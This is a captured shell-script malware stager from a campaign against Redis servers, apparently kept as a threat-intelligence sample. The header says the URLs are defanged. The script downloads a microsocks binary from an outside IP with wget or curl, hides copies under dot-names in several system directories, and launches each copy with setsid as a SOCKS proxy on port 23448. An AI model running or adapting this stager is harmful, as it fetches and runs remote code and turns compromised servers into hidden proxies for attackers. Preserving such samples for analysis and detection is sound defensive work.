#!/bin/sh
# ==============================================================================
# 14_Redis_Microsocks_Proxy — Ondata 3 Stager Dinamico (/d?p=23448)
# SHA-256: 6e31b0b992be26ea1312473ebe5d1164e400f4dc077c258f084f21a7685f7ec8
# Cattura: 2026-12-07T17:02:43.629Z (523 byte)
# NOTA: URL defangati a scopo di sola documentazione statica.
# ==============================================================================

M=/var/tmp/.a4m2.23448
if [ ! -f $M ] || ! bash -c 'exec 3<>/dev/tcp/127.0.0.1/23448' 2>/dev/null; then
  pkill -f '[.]a4m -p 23448' >/dev/null 2>&1
  F=/var/tmp/.a4m2
  (wget -qO $F hxxp://54.86.87[.]30:8899/microsocks || curl -fsS -o $F hxxp://54.86.87[.]30:8899/microsocks) >/dev/null 2>&1
  chmod +x $F 2>/dev/null
  for P in /var/tmp /root /opt /usr/local/bin /dev/shm /tmp; do
    cp $F $P/.a4m2 2>/dev/null; chmod +x $P/.a4m2 2>/dev/null
    ( setsid $P/.a4m2 -p 23448 >/dev/null 2>&1 & )
  done
  touch $M
fi
